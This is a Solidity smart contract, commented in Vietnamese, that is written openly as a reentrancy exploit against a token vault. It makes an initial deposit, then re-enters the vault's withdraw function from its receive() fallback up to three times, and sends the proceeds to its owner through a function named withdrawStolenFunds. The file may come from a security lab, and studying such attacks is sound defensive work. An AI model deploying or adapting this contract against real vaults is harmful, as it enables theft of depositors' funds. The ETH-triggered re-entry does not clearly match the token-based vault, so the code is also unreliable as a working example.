// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVault {
    function deposit(uint256 amount) external;
    function withdraw(uint256 shareAmount) external;
    function shares(address user) external view returns (uint256);
    function token() external view returns (address);
}

interface IERC20 {
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

/**
 * @title ReentrancyAttacker
 * @notice Contract tấn công Vault thông qua Reentrancy
 * @dev Sử dụng fallback/receive để tạo reentrancy loop khi nhận ETH
 * Hoặc exploit thông qua malicious ERC20 token
 */
contract ReentrancyAttacker {
    IVault public targetVault;
    address public owner;
    bool public attacking;
    uint256 public attackCount;
    uint256 public maxAttacks = 3;
    
    constructor(address _vault) {
        targetVault = IVault(_vault);
        owner = msg.sender;
    }
    
    /**
     * @dev Bước 1: Deposit vào vault để có shares
     */
    function initialDeposit(uint256 amount) external {
        require(msg.sender == owner, "Not owner");
        
        address token = targetVault.token();
        IERC20(token).approve(address(targetVault), amount);
        targetVault.deposit(amount);
    }
    
    /**
     * @dev Bước 2: Bắt đầu tấn công bằng cách withdraw
     */
    function attack(uint256 shareAmount) external {
        require(msg.sender == owner, "Not owner");
        attacking = true;
        attackCount = 0;
        targetVault.withdraw(shareAmount);
        attacking = false;
    }
    
    /**
     * @dev Fallback function - được gọi khi nhận ETH
     * Tạo reentrancy nếu vault gửi ETH
     */
    receive() external payable {
        if (attacking && attackCount < maxAttacks) {
            attackCount++;
            uint256 shares = targetVault.shares(address(this));
            if (shares > 0) {
                targetVault.withdraw(shares);
            }
        }
    }
    
    /**
     * @dev Rút tất cả token về owner
     */
    function withdrawStolenFunds() external {
        require(msg.sender == owner, "Not owner");
        address token = targetVault.token();
        uint256 balance = IERC20(token).balanceOf(address(this));
        IERC20(token).transfer(owner, balance);
    }
    
    /**
     * @dev Kiểm tra số dư token
     */
    function getTokenBalance() external view returns (uint256) {
        address token = targetVault.token();
        return IERC20(token).balanceOf(address(this));
    }
}
